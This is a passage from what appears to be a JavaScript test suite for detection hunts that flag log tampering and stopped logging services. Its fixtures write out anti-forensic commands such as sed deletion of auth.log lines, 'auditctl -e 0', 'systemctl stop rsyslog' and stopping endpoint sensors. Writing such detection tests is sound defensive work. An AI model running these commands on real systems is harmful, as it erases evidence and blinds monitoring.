  ['finds', 'truncate, or a shell with >', [file('FileModified', '/var/log/syslog', { Truncated: true })], [{ What: ['emptied'] }]],
  ['finds', 'the output of the sensor', [file('FileDeleted', '/var/log/yelloweye/events-2026011011.json', {}, rm)], [{ SystemLogs: 1 }]],
  ['finds', "a system log before an application's own", [file('FileDeleted', '/var/log/app/app.log.7', {}, by('/usr/bin/java')), file('FileDeleted', '/var/log/secure', {}, rm)], [{ SystemLogs: 1 }, { SystemLogs: 0 }]],
  ['quiet', 'logrotate, journald, auditd and the sensor remove old files', [file('FileRenamed', '/var/log/auth.log.1', {}, by('/usr/sbin/logrotate'), { PreviousFolderPath: '/var/log/auth.log' }), file('FileDeleted', '/var/log/journal/m/a.journal', {}, by('/usr/lib/systemd/systemd-journald')),
    file('FileDeleted', '/var/log/audit/audit.log.4', {}, by('/usr/sbin/auditd')), file('FileDeleted', '/var/log/yelloweye/events-1.json', {}, by('/usr/local/libexec/yelloweye/yelloweyed'))]],
  ['quiet', 'a log is opened, a new one is made, a file elsewhere is deleted', [file('FileModified', '/var/log/auth.log'), file('FileCreated', '/var/log/app/new.log'), file('FileDeleted', '/tmp/auth.log')]],
  ['evasion', 'lines are taken out with sed -i: a new file over the old one', [file('FileRenamed', '/var/log/auth.log', {}, by('/usr/bin/sed', 'sed -i /203.0.113.9/d /var/log/auth.log'), { PreviousFolderPath: '/var/log/sedAbc123' })], [{ SystemLogs: 1, What: ['renamed or replaced'] }]],
  ['evasion', 'the log is moved away', [file('FileRenamed', '/tmp/x', {}, by('/usr/bin/mv'), { PreviousFolderPath: '/var/log/secure' })], [{ Logs: ['/var/log/secure'], SystemLogs: 1 }]],
  ['evasion', 'a link to /dev/null in its place', [file('FileCreated', '/var/log/lastlog', { SymlinkTarget: '/dev/null' }, by('/usr/bin/ln'))], [{ What: ['led to /dev/null'] }]],
  ['evasion', 'a program that calls itself logrotate', [file('FileDeleted', '/var/log/secure', {}, by('/tmp/logrotate'))], 1],
  ['blind', 'a record is overwritten in place', [file('FileModified', '/var/log/wtmp', {}, by('/tmp/wipe'))]],
]);

const ended = (ago, name, extra, cols = {}) => ev('ProcessExited', ago, { FileName: name, FolderPath: `/usr/sbin/${name}`, ProcessId: 700, ProcessUniqueId: 'b:700:1', ...cols }, extra, { FileName: undefined, FolderPath: undefined, CommandLine: undefined, AccountName: undefined, ParentFileName: undefined, Id: 1 });
const started = (ago, name) => proc(ago, `/usr/sbin/${name}`, `/usr/sbin/${name} -n`, by('/usr/lib/systemd/systemd'));
hunt('logging-stopped', [
  ['finds', 'systemctl stop rsyslog (Atomic Red Team T1685)', [proc(30, '/usr/bin/systemctl', 'systemctl stop rsyslog'), ended(30, 'rsyslogd', { ExitCode: 0 })], [{ What: 'told to stop', Detail: 'systemctl stop rsyslog' }, { What: 'ended and did not come back', Detail: 'rsyslogd, exit code 0' }]],
  ['finds', 'the ways to say it', ['systemctl disable --now auditd', 'systemctl --now mask systemd-journald.service', 'service auditd stop', '/bin/sh /etc/init.d/rsyslog stop', 'chkconfig auditd off', 'update-rc.d rsyslog disable', 'pkill -9 rsyslogd', 'killall auditd',
    'systemctl stop yelloweyed', 'systemctl kill -s STOP falcon-sensor'].map((c) => proc(30, '/usr/bin/x', c)), 10],
  ['finds', 'audit rules are switched off (Atomic Red Team T1562.012)', [proc(30, '/usr/sbin/auditctl', 'auditctl -e 0'), proc(30, '/usr/sbin/auditctl', 'auditctl -D')], [{ What: 'audit rules switched off' }, { What: 'audit rules switched off' }]],
  ['quiet', 'a restart, and an auditd that puts itself into the background', [ended(30, 'rsyslogd', { ExitCode: 0 }), started(29.9, 'rsyslogd'), started(30, 'auditd'), ended(29.99, 'auditd', { ExitCode: 0 })]],
  ['quiet', 'other services, and questions', ['systemctl stop nginx', 'systemctl status auditd', 'systemctl restart rsyslog', 'systemctl enable auditd', 'grep stop /var/log/auditd.txt', 'pkill nginx', 'cat /etc/systemd/system/auditd.service'].map((c) => proc(30, '/usr/bin/x', c)).concat(
    [proc(30, '/usr/sbin/auditctl', 'auditctl -s'), proc(30, '/usr/sbin/auditctl', 'auditctl -e 1'), ended(30, 'nginx', { ExitCode: 0 }), proc(30, '/usr/sbin/useradd', 'useradd -D')])],
  ['quiet', 'a service that ended a minute ago: it may be coming back', [ended(1, 'rsyslogd', { ExitCode: 0 })]],
  ['evasion', 'the process is killed without any of these commands', [ended(30, 'auditd', { Signal: 9 })], [{ What: 'ended and did not come back', Detail: 'auditd, killed by signal 9' }]],
  ['evasion', 'systemd is asked over D-Bus', [proc(30, '/usr/bin/busctl', 'busctl call org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager StopUnit ss auditd.service replace')], 1],
  ['evasion', 'the restart is on another host', [ended(30, 'auditd', { ExitCode: 0 }), { ...started(29, 'auditd'), DeviceName: 'db-01', DeviceId: 'id-db-01' }], 1],
  ['finds', 'what the kernel says itself: auditing off, a rule gone, SELinux permissive', [ev('AuditConfigChanged', 32, {}, { Operation: 'set', Setting: 'audit_enabled', Value: '0', OldValue: '1' }), ev('AuditConfigChanged', 31, {}, { Operation: 'remove_rule', RuleKey: 'identity' }),
    ev('SecurityPolicyChanged', 30, {}, { Source: 'selinux', Operation: 'set_enforcing', Value: '0', OldValue: '1' }), ev('SecurityPolicyChanged', 29, {}, { Source: 'apparmor', Operation: 'profile_remove', Profile: 'nginx' })],
    [{ What: 'auditing switched off' }, { What: 'audit rule removed', Detail: 'identity' }, { What: 'SELinux no longer enforces' }, { What: 'AppArmor profile removed' }]],
  ['quiet', 'the other way round, one that did not work, and systemd at the end of its patience', [ev('AuditConfigChanged', 32, {}, { Operation: 'set', Setting: 'audit_enabled', Value: '1', OldValue: '0' }), ev('AuditConfigChanged', 31, {}, { Operation: 'add_rule', RuleKey: 'x' }),
    ev('AuditConfigChanged', 31, {}, { Operation: 'remove_rule', RuleKey: 'x', Failed: true }), ev('SecurityPolicyChanged', 30, {}, { Source: 'selinux', Operation: 'set_enforcing', Value: '1', OldValue: '0' }),
    ev('ProcessSignaled', 30, {}, { Signal: 9, SignalName: 'SIGKILL', TargetPid: 7, TargetFileName: 'auditd' }, by('/usr/lib/systemd/systemd', '/sbin/init', { Id: 1 })), ev('ProcessSignaled', 30, {}, { Signal: 9, SignalName: 'SIGKILL', TargetPid: 7, TargetFileName: 'nginx' }),
    ev('ProcessSignaled', 30, {}, { Signal: 1, SignalName: 'SIGHUP', TargetPid: 7, TargetFileName: 'rsyslogd' })]],
  ['evasion', 'the service is frozen and not ended', [ev('ProcessSignaled', 30, {}, { Signal: 19, SignalName: 'SIGSTOP', TargetPid: 7, TargetFileName: 'auditd' }, by('/tmp/x'))], [{ What: 'sent SIGSTOP' }]],
  ['blind', 'the same program is started for a moment', [ended(30, 'rsyslogd', { Signal: 9 }), proc(29, '/usr/sbin/rsyslogd', 'rsyslogd -v')]],
]);

for (const name of Object.keys(hunting).filter((n) => !only || n === only)) {
  t.check(`${name}: has tests of every kind`, () => { for (const k of ['finds', 'quiet', 'evasion']) assert.ok(kinds[name] && kinds[name].has(k), `no test that ${k}`); });
  t.check(`${name}: says its technique and its source`, () => assert.ok(/^\/\/ ATT&CK: T\d{4}/m.test(hunting[name]) && /^\/\/ Sources?: https:\/\//m.test(hunting[name])));
}
t.done();
